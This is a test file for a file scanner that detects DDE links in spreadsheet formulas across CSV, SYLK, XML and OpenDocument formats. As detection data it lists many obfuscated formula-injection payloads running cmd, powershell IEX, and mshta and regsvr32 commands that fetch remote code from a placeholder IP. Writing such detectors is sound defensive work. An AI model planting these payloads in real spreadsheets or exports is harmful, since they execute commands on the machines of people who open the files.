"""DDE links in formulas: CSV, SYLK, web pages Excel opens, XML spreadsheets and OpenDocument (dde.py)."""
import itertools
import time

import pytest

from zscan import dde
from zscan.dde import OFFICE_LINK, OTHER_LINK, RUNS_COMMAND as RUNS, STARTS_PROGRAM as STARTS
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import build_eml, excel_2003_xml, make_zip, ods_content, sheet_xml

CMD = "=cmd|'/c calc.exe'!A1"


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False), own_hashes=frozenset())


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def links(data, name="a.csv") -> list:
    """The programs and topics of the DDE links in a file."""
    return [(link.service, link.topic) for link in dde.links(name, data if isinstance(data, bytes) else data.encode())]


def rated(service, topic) -> dict:
    return {f.title: f.severity for f in dde.rate([dde.Link(service, topic)])}


# ---------------------------------------------------------------- what a link does

@pytest.mark.parametrize("service, topic", [
    ("cmd", "/c calc.exe"), ("CMD.EXE", "/c calc.exe"), ("WmiC", "process call create notepad"),
    ("powershell", "-w hidden IEX 1"), (r"C:\Windows\System32\mshta", "http://203.0.113.9/a.hta"),
    ("rundll32", "URL.dll,OpenURL calc.exe"),
    ("rundll321234567890abcdefghijklmnopqrstuvwxyz", "URL.dll,OpenURL calc.exe"),   # Excel reads 8 characters of a name
    ("MSEXCEL", r"\..\..\..\Windows\System32\regsvr32 /s /n /u /i:http://203.0.113.9/x.sct scrobj.dll"),
    ("MSEXCEL", r"\..\..\..\Windows\System32\cmd.exe /c calc.exe"), ("MSEXCEL", r"\..\..\..\Windows\System32\mshta"),
    ('"cmd" ', "/c calc.exe"), (" 'cmd.exe'", "/c calc.exe"),
    ("x", "cmd.exe /c calc"), ("x", "a & cmd /c calc"),
])
def test_command_interpreters(service, topic):
    assert rated(service, topic) == {RUNS: 5}


@pytest.mark.parametrize("service, topic", [
    ("excel", r"\..\..\..\Users\Public\update"),            # out of the folder of Excel itself
    ("winword", "/mMacro1"), ("excel", "/r C:\\a.xls"),
    ("calc", "/x"), ("anything", r"C:\Users\Public\update.exe"), ("x", "a.vbs"),
    (r"C:\tools\run", "a"), ("run.exe", "a"), (r"\\203.0.113.9\share\run", "a"),
    ("hwclient", "https://example.com/a"), ("hwclient", r"\\203.0.113.9\share\a"),
])
def test_other_programs(service, topic):
    assert rated(service, topic) == {STARTS: 4}


@pytest.mark.parametrize("service, topic, title", [
    ("Excel", r"C:\data\[book.xlsx]Sheet1", OFFICE_LINK), ("Excel", "System", OFFICE_LINK),
    ("WinWord", r"\\server\share\letter.docx", OFFICE_LINK), ("soffice", "/home/me/a.ods", OFFICE_LINK),
    ("MSAccess", r"C:\db.mdb;TABLE Orders", OFFICE_LINK),
    # Why links exist: prices, and what machines measure. Some topics are named like programs.
    ("MT4", "BID", OTHER_LINK), ("BLP", "M", OTHER_LINK), ("RSLinx", "PLC5", OTHER_LINK), ("RSLinx", "HH", OTHER_LINK),
    ("RSLinx", "CMD", OTHER_LINK), ("RSLinx", "HH total", OTHER_LINK), ("kepdde", "/Channel1/Device1", OTHER_LINK), ("notepad", r"C:\a.txt", OTHER_LINK),
    ("REUTER", "quotes.example.com", OTHER_LINK),
    (r"\\HMI1\VIEW", "TAGNAME", OTHER_LINK), (r"\\HMI1\NDDE$", "prices$", OTHER_LINK),      # another computer's (NetDDE)
])
def test_ordinary_links_are_only_noted(service, topic, title):
    assert rated(service, topic) == {title: 1}


def test_many_links_are_told_once():
    data = [dde.Link("MT4", f"T{i}") for i in range(300)] + [dde.Link("cmd", "/c calc", "line 7")] * 3
    found = {f.title: f for f in dde.rate(data)}
    assert set(found) == {RUNS, OTHER_LINK} and {f.group for f in found.values()} == {dde.GROUP}
    assert found[RUNS].detail == "line 7: cmd /c calc"
    assert found[OTHER_LINK].detail == "MT4 T0; MT4 T1; MT4 T2 and 297 more"
    assert dde.rate([]) == dde.rate([dde.Link(" ", "/c calc")]) == []


def test_what_is_shown_is_short_and_printable():
    detail = dde.rate([dde.Link("cmd", "/c a\x1b[31m\r\n\tb " + "x" * 5000)])[0].detail
    assert detail.startswith("cmd /c a [31m b xxx") and len(detail) < 300 and detail.isprintable()


# ---------------------------------------------------------------- formulas in text files

@pytest.mark.parametrize("formula", [
    "=cmd|' /C calc'!A0",
    "=cmd|' /C calc'!'A1'",
    "=cmd|'/c calc.exe'!_xlbgnm.A1",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "=2+5+cmd|' /C calc'!A0",
    "-1+cmd|' /C calc'!A0",
    '=AAAA+BBBB-CCCC&"Hello"/12345&cmd|\'/c calc.exe\'!A',
    "=cmd|'/c calc.exe'!A*cmd|'/c calc.exe'!A",
    "+thespanishinquisition(cmd|'/c calc.exe'!A",
    "=         cmd|'/c calc.exe'!A",
    "=A1:cmd|'/c calc.exe'!A",
    "=cmd | '/c calc.exe' ! A",
    "='cmd'|'/c calc.exe'!A",
    "=cmd|calc!A0",
    "=WmiC|'process call create calc'!A",
    "=rundll321234567890abcdefghijklmnopqrstuvwxyz|'URL.dll,OpenURL calc.exe'!A",
    r"=msexcel|'\..\..\..\Windows\System32\cmd.exe /c calc.exe'!'A1'",
    "=cmd|'/c echo it''s | more'!A",
    '=DDE("cmd";"/C calc";"!A0")',                          # LibreOffice's and OpenOffice's way
    '=1+dde ( "cmd" , "/C calc" , "A0" )',
    '=DDE("c"&"md";"/C " & "calc";"A0")',
    "\uff1dcmd|'/c calc.exe'!A",                            # full-width signs, read by Japanese Excel
    "\uff20SUM(1)*cmd|'/c calc.exe'!A",
])
def test_every_way_attacks_write_the_formula(formula):
    for cell in (formula, '"' + formula.replace('"', '""') + '"'):
        found = dde.findings("a.csv", f"Name,Total\r\nBob,{cell}\r\nEve,5\r\n".encode())
        assert [f.title for f in found] == [RUNS], cell
        assert found[0].detail.startswith("line 2: ")


def test_the_command_is_shown_as_written():
    assert links("=cmd|'/c echo \"it''s\" | more'!A") == [("cmd", '/c echo "it\'s" | more')]
    assert links("\"=cmd|'/c echo \"\"a,b\"\"'!A\"") == [("cmd", '/c echo "a,b"')]
    assert links("=x|'a'!b+cmd|'/c b'!c") == [("x", "a"), ("cmd", "/c b")]
    assert links("=cmd|'/c \"\"a\"\"'!A") == [("cmd", '/c ""a""')]
    assert links('=DDE("cmd";"/c ""a""";"b")') == [("cmd", '/c "a"')]
    assert links("=MT4|'\u00dcbersicht \u20ac'!A") == [("MT4", "\u00dcbersicht \u20ac")]


@pytest.mark.parametrize("before", ["", "Bob,", "Bob;", "Bob\t", "Bob,Total\r\n", "Bob\r", "Bob\n", '"a, b",', '"a ""b""";', '"",',
                                    'a"b,', '5" pipe;', 'Bob, "a,', '"first\nsecond",', "x|y!z,", "-5,", '=A1,5" pipe,'])
def test_where_a_formula_can_start(before):
    for cell in (CMD, "  " + CMD, f'"{CMD}"', f'" {CMD}"', '""' + CMD, '" "' + CMD):
        assert links(before + cell) == [("cmd", "/c calc.exe")]


def test_a_quote_that_ends_in_the_middle_of_a_formula():
    """Excel adds what follows the closing quote to the cell."""
    for formula, link in ((CMD, ("cmd", "/c calc.exe")), ("=cmd|calc!A0", ("cmd", "calc"))):
        for i in range(len(formula) + 1):
            assert links(f'"{formula[:i]}"{formula[i:]}') == [link], i


@pytest.mark.parametrize("text", [
    f'1,"see\r\n{CMD}\r\nthere"', f'1;"see\r\n{CMD}\r\nthere"', f'1,"a;{CMD}"',           # a cell of its own where the other
])                                                                                           # sign separates cells
def test_formulas_only_some_would_see(text):
    assert links(text) == [("cmd", "/c calc.exe")]


def test_tabs_separate_cells_where_excel_goes_by_them():
    text = f'a,"b\t{CMD}\t"'
    assert links(text) == [] and links(text, "a.tsv") == links(text, "a.xls") == links(text.encode("utf-16")) == [("cmd", "/c calc.exe")]


@pytest.mark.parametrize("text", [
    "'" + CMD,                                  # how exports make a formula harmless
    f"Bob,'{CMD}", f'Bob,"\'{CMD}"',
    f'Bob,"\t{CMD}"', f'"\t{CMD}"', f'Name\r\n"\t{CMD}"\r\n',          # and OWASP's way: a tab inside the quotes
    CMD[1:], f"see {CMD}", f"Bob,run {CMD[1:]},x",
    f'Bob,"a,{CMD}"', f'Bob,",{CMD}"', f'"first\n{CMD}"', f'"a ""b"",{CMD}"',        # commas and lines inside quotes
    '=HYPERLINK("https://example.com/?q=a|b!c","x")', '"=HYPERLINK(""https://example.com/?q=a|b!c"",""x"")"',
    "=A1|B1", "=SUM(A1,B1)!", "=A1+B1,x|y", "a|b\r\nc!d", "=added(1)", "| a | b! |", "=1|a!b",
    '=MYDDE("cmd";"/c calc.exe";"a")', "=1\r\na|b!c", f'"""{CMD}"', f'"""{CMD}"""',
])
def test_what_is_no_formula_with_a_link(text):
    assert links(text) == []


@pytest.mark.parametrize("encode", [
    lambda s: s.encode("utf-8-sig"), lambda s: s.encode("utf-16"), lambda s: b"\xfe\xff" + s.encode("utf-16-be"),
    lambda s: s.encode("utf-16-le"), lambda s: s.encode("utf-16-be"),
    lambda s: b"\0" * 9 + b"\0\0".join(bytes([c]) for c in s.encode()),                     # Excel skips null bytes
    lambda s: b"\x01\x02\xff\xfe\x90" * 1000 + b"\r\n" + s.encode(),                        # junk in front
    lambda s: s.replace("=", "\u20ac5\r\n=").encode("cp1252"), lambda s: s.replace("=", "\uff1d").encode("shift-jis"),
    lambda s: s.replace("=", "\uff1d").encode("utf-16"),
])
def test_encodings_and_junk(encode):
    assert links(encode(CMD)) == [("cmd", "/c calc.exe")]


def test_a_separator_the_file_names_itself():
    assert links(f"sep=~\r\nBob~{CMD}") == [("cmd", "/c calc.exe")] and links(f"Bob~{CMD}") == []
    assert links(f'sep=|\r\nBob|"{CMD}"') == [("cmd", "/c calc.exe")]


def test_a_formula_ends_with_its_line():
    assert links("=1,a|b!c\r\ncmd|x!y") == [("a", "b")]


def test_formulas_over_several_lines():
    assert links("Bob,\"=1+\n\ncmd|'/c\ncalc.exe'!A1\"\r\nEve") == [("cmd", "/c\ncalc.exe")]


@pytest.mark.parametrize("name", ["a.csv", "DATA.CSV", "a.tsv", "a.tab", "a.slk", "a.dif", "a.xls", "a.xlt", "a.csv. ", "x.zip!b/a.csv"])
def test_names_excel_opens(name):
    assert links(CMD, name) == [("cmd", "/c calc.exe")]


@pytest.mark.parametrize("name", ["a.txt", "payloads.md", "csv", "a.csv.txt", "a.xlsx", "app.log"])
def test_other_text_files_are_text(name):
    assert links(CMD, name) == []


def test_text_files_in_a_scan(scanner, tmp_path):
    data = f"Name,Total\r\nBob,{CMD}\r\n".encode()
    rep = scan(scanner, tmp_path, "invoices.csv", data)
    assert rep.verdict == "malicious" and {f.title: f.detail for f in rep.findings}[RUNS] == "line 2: cmd /c calc.exe"
    assert scan(scanner, tmp_path, "invoices.txt", data).verdict == "clean"
    assert scan(scanner, tmp_path, "gif.csv", b"GIF89a\r\n" + data).verdict == "malicious"
    assert scan(scanner, tmp_path, "pdf.csv", b"%PDF-1.4\r\n" + data).verdict == "malicious"
    assert scan(scanner, tmp_path, "mail.eml", build_eml(attachments=[("a.zip", make_zip({"in/a.csv": data}))])).verdict == "malicious"
    assert scan(scanner, tmp_path, "prices.csv", b"Name,Price\r\nEUR,=MT4|BID!EURUSD\r\n-5,+3\r\n").verdict == "clean"


# ---------------------------------------------------------------- SYLK

@pytest.mark.parametrize("record", [
    "C;X1;Y1;K0;ECMD|'/c calc.exe'!A0",
    "C;X1;Y1;ECMD|'/c calc.exe'!A0;K0",
    'C;Y1;K"a;;b";ECMD|\'/c calc.exe\'!A0',
    "C;Y1;K;;;ECMD|'/c calc.exe'!A0",
    "NN;Na;ECMD|'/c calc.exe'!A0",
    "C;X1;Y1;EC\x1b$=D|'/c calc.exe'!A0",                   # a character as an escape: 0x4D, "M"
    "C;X1;Y1;ECMD\x1b'<'/c c\x1b&1lc.exe'!A0",               # and the "|"
    'C;X1;Y1;EDDE("cmd";;"/c calc.exe";;"A1")',
])
def test_sylk(record):
    for name in ("a.slk", "a.csv", "a.txt"):
        found = links(f"ID;PWXL;N;E\r\n{record}\r\nE\r\n", name)
        assert [(s.lower(), t) for s, t in found] == [("cmd", "/c calc.exe")]


def test_sylk_details():
    text = "ID;PWXL;N;E\r\nC;X1;Y1;K0\r\nC;X2;ECMD|'/c calc.exe'!A0\r\nE\r\n"
    assert [f.detail for f in dde.findings("a.slk", text.encode())] == ["line 3: CMD /c calc.exe"]
    assert links(text.encode("utf-16-le"), "a.txt") == [("CMD", "/c calc.exe")]


def test_sylk_escapes_that_end_in_a_semicolon():
    assert links("ID;P\nC;Ecmd|'/c \x1b&;x\x1b#;;K0;y'!A0;K1\n", "a.slk") == []             # the field ends at ";K0"
    assert links("ID;P\nC;Ecmd|'/c \x1b&;x\x1b#;y;;z'!A0;K1\n", "a.slk") == [("cmd", "/c kx;y;z")]


@pytest.mark.parametrize("text", [
    "ID;PWXL\r\nC;X1;Y1;K\"run cmd|'/c calc.exe'!A0\"\r\nE\r\n",                             # a value, no expression
    "ID;PWXL\r\nC;X1;Y1;K\"a;;Ecmd|'/c calc.exe'!A0\"\r\nE\r\n",
    "ID;Name;City\r\n1;cmd|x!y;Exeter\r\n",                                                  # a CSV file, really
])
def test_sylk_text_that_is_no_formula(text):
    assert links(text, "a.slk") == []


# ---------------------------------------------------------------- web pages with a spreadsheet's name

@pytest.mark.parametrize("cell", [
    f"<td>{CMD}</td>", f"<td>\r\n {CMD}\r\n</td>", "<td>&#61;cmd|&#39;/c calc.exe&#39;!A1</td>",
    "<td>&#10;&#160;=cmd&#124;'/c calc.exe'!A1</td>", "<td>=DDE(\"cmd\";\"/c calc.exe\";\"a\")</td>",
    f'<td x:fmla="{CMD}">0</td>', "<td x:fmla='=cmd|&#39;/c calc.exe&#39;!A1'>0</td>",
    "<td><b>=c<!-- x -->md|</b>'/c calc.exe'!A1</td>", "<td>+1<br>=cmd|'/c calc.exe'!A1</td>",
])
def test_web_pages_named_xls(cell):
    page = f"<html><body>\r\n<table><tr><td>-5</td>{cell}</tr></table></body></html>"
    assert links(page, "a.xls") == [("cmd", "/c calc.exe")] and links(page, "a.html") == []
    assert links(page.replace("=c", "'=c").replace("=D", "'=D").replace("&#61;", "'="), "a.xls") == []


# ---------------------------------------------------------------- XML spreadsheets and OpenDocument

@pytest.mark.parametrize("name, data", [
    ("a.xls", f"<table><tr><td>&#{'0' * 5000}61;cmd|'/c calc.exe'!A1</td></tr></table>"),
    ("a.xls", f"<table><tr><td x:fmla=\"&#{'0' * 5000}61;cmd|'/c calc.exe'!A1\">0</td></tr></table>"),
    ("a.xml", excel_2003_xml("", f"=cmd&#{'0' * 5000}124;'/c calc.exe'!A1")),
    ("a.xml", sheet_xml(f"cmd&#{'0' * 5000}124;'/c calc.exe'!A1")),
])
def test_references_with_very_many_digits(name, data):
    """Excel ignores the zeros in front. Python refuses to read a number with so many."""
    assert links(data, name) == [("cmd", "/c calc.exe")]


@pytest.mark.parametrize("data", [
    excel_2003_xml("cmd|/c calc.exe"),
    excel_2003_xml("", "=cmd|'/c calc.exe'!A1"), excel_2003_xml("", "=1+cmd&#x7C;&apos;/c calc.exe'!A1"),
    excel_2003_xml("cmd|/c calc.exe").replace(b"Path>", b"x:Path >"),
    excel_2003_xml("<![CDATA[cmd|]]><!-- x -->/c calc.exe"), excel_2003_xml(" cmd | /c calc.exe "),
    excel_2003_xml().replace(b"<Table>", b"<NamedRange ss:Name='a' ss:RefersTo=\"=cmd|&apos;/c calc.exe&apos;!A1\"/><Table>"),
    excel_2003_xml("cmd|/c calc.exe").decode().encode("utf-16"),
    sheet_xml("cmd|'/c calc.exe'!A1"), sheet_xml("cmd&#124;'/c calc.exe'!A1", "x"), sheet_xml("<![CDATA[cmd|'/c calc.exe'!A1]]>"),
    sheet_xml("cmd|<![CDATA['/c calc.exe'!A1]]>"), sheet_xml("cmd|<!-- x -->'/c calc.exe'!A1"),
    sheet_xml("cmd|'/c calc.exe'!A1").replace(b"<f>", b'<x:definedName name="a">').replace(b"</f>", b"</x:definedName>"),
    sheet_xml("cmd|'/c calc.exe'!A1").replace(b"<f>", b'<f t="shared" ref="A1:B9">'),
    sheet_xml("cmd|'/c calc.exe'!A1").replace(b"http://schemas.openxmlformats.org/spreadsheetml/2006/main",
                                              b"http://purl.oclc.org/ooxml/spreadsheetml/main"),
    ods_content("of:=DDE(&quot;cmd&quot;;&quot;/c calc.exe&quot;;&quot;A1&quot;)"), ods_content("msoxl:=cmd|'/c calc.exe'!A1"),
    ods_content("", "cmd", "/c calc.exe"),
])
def test_xml_spreadsheets(scanner, tmp_path, data):
    for name in ("a.xml", "a.xls"):
        assert set(links(data, name)) == {("cmd", "/c calc.exe")}
    rep = scan(scanner, tmp_path, "a.xml", data)
    assert rep.verdict == "malicious" and [f.title for f in rep.findings if f.group == dde.GROUP] == [RUNS]


def test_both_places_of_an_xml_spreadsheet_count_once():
    found = dde.findings("a.xml", excel_2003_xml("cmd|/c calc.exe", "=cmd|'/c calc.exe'!A1"))
    assert [(f.title, f.detail) for f in found] == [(RUNS, "cmd /c calc.exe")]


@pytest.mark.parametrize("data", [
    excel_2003_xml(r"C:\data\[book.xls]Sheet1", "=SUM(A1:B2)&quot;a|b!&quot;"),
    excel_2003_xml().replace(b">x<", b">=cmd|'/c calc.exe'!A1<"),                            # text in a cell
    excel_2003_xml("C:\\R&#38;D\\a.xls"), excel_2003_xml().replace(b"<Table>", b"<!-- <Path>cmd|/c calc.exe</Path> --><Table>"),
    excel_2003_xml().replace(b"<Table>", b"<![CDATA[ <Path>cmd|/c calc.exe</Path> ]]><Table>"),
    sheet_xml('IF(A1="a|b!c",1,2)'), sheet_xml("1").replace(b"<v>0", b"<v>cmd|'/c calc.exe'!A1"),
    sheet_xml("cmd|'/c calc.exe'!A1").replace(b"spreadsheetml", b"other"),                  # no spreadsheet
    ods_content("of:=ADDED(&quot;cmd&quot;;&quot;/c calc.exe&quot;)"),
    b"<config><f>cmd|'/c calc.exe'!A1</f></config>",
])
def test_xml_without_a_link(data):
    assert links(data, "a.xml") == []


def test_links_in_opendocument_files(scanner, tmp_path):
    """LibreOffice starts the program itself: its name with ".exe", and the topic."""
    ods = make_zip({"mimetype": b"application/vnd.oasis.opendocument.spreadsheet", "content.xml": ods_content("", "cmd", "/c calc.exe")})
    assert scan(scanner, tmp_path, "a.ods", ods).verdict == "malicious"
    text = (b'<?xml version="1.0"?><office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0"><text:dde-'
            b'connection-decls><text:dde-connection-decl office:name="a" office:dde-application="cmd" office:dde-topic="/c calc.exe" '
            b'office:dde-item="A1"/></text:dde-connection-decls></office:document-content>')
    assert links(text, "content.xml") == [("cmd", "/c calc.exe")]
    own = make_zip({"content.xml": ods_content("of:=DDE(&quot;soffice&quot;;&quot;/home/me/a.ods&quot;;&quot;A1&quot;)", "soffice", "/home/me/a.ods")})
    rep = scan(scanner, tmp_path, "b.ods", own)
    assert rep.verdict == "clean" and [f.title for n in rep.iter_tree() for f in n.findings] == [OFFICE_LINK]


# ---------------------------------------------------------------- limits, and files built to be slow

def test_too_many_formulas_are_reported(monkeypatch):
    def titles(data, name="a.csv"):
        return [f.title for f in dde.findings(name, data.encode())]
    monkeypatch.setattr(dde, "MAX_FORMULAS", 5)
    monkeypatch.setattr(dde, "MAX_BARS", 7)
    for name, start, link in (("a.csv", "", "=a|b!c\n"), ("a.slk", "ID;P\n", "C;Ea|b!c\n"), ("a.xls", "<table>", "<td>=a|b!c</td>"),
                              ("a.xml", "<w xmlns='urn:schemas-microsoft-com:office:spreadsheet'>", "<Cell Formula='a|b!c'/>")):
        assert titles(start + 5 * link, name) == [OTHER_LINK], name
        assert titles(start + 6 * link, name) == [OTHER_LINK, dde.TOO_MANY], name
    assert titles(6 * "a|b!c\n") == [] and titles(7 * "a|b!c\n") == [dde.TOO_MANY]
    assert titles("ID;P\n" + 5 * "C;Ea|b\n", "a.slk") == [] and titles("ID;P\n" + 6 * "C;Ea|b\n", "a.slk") == [dde.TOO_MANY]
    assert len(links("=" + "+".join(f"a{i}|b!c" for i in range(9)))) == 5



BIG = 4 << 20


@pytest.mark.parametrize("name, data", [
    ("a.csv", b"a|b!c," * (BIG // 6)), ("a.csv", b"=" + b"a|b!c," * (BIG // 6)), ("a.csv", b"a|b!c\n" * (BIG // 6)),
    ("a.csv", b"x|y!z," + b'"",' * (BIG // 3)), ("a.csv", b"x|y!z\n" + b"-1\n" * (BIG // 3)),
    ("a.csv", b'x|y!z,"=' + b'""' * (BIG // 2)), ("a.csv", b"=x|'" + b"''" * (BIG // 2)), ("a.csv", b"=" + b"x|'a" * (BIG // 4)),
    ("a.csv", b"=" + b"'" * BIG), ("a.csv", b"=" + b"a" * BIG + b"|b!c"), ("a.csv", b"=x|y!" + b" " * BIG), ("a.csv", b"=x" + b" " * BIG + b"|y!"),
    ("a.csv", b"|" * BIG), ("a.csv", b"dde(" * (BIG // 4)), ("a.csv", b'=dde("' * (BIG // 6)), ("a.csv", b"\0" * BIG),
    ("a.slk", b"ID;P\n" + b";" * BIG + b"Ea|b!c"), ("a.slk", b"ID;P\n" + b"\x1b" * BIG), ("a.slk", b"ID;P\n" + b"C;Ea|b!c\n" * (BIG // 9)),
    ("a.xls", b"<table>" + b">=a|" * (BIG // 4)), ("a.xls", b"<table>" + b"&#" * (BIG // 2)), ("a.xls", b"<td>=" + b"a|b!" * (BIG // 4)),
    ("a.xml", b"<w xmlns='urn:schemas-microsoft-com:office:spreadsheet'>" + b"<Cell Formula='a|'/>" * (BIG // 20)),
    ("a.xml", b"<w xmlns='urn:schemas-microsoft-com:office:spreadsheet'>" + b"<Path>" * (BIG // 6)),
    ("a.xml", b"<w xmlns='urn:schemas-microsoft-com:office:spreadsheet'>" + b"<f><![CDATA[" * (BIG // 12)),
], ids=itertools.count())
def test_slow_files_are_quick(name, data):
    start = time.perf_counter()
    dde.findings(name, data)
    assert time.perf_counter() - start < 8
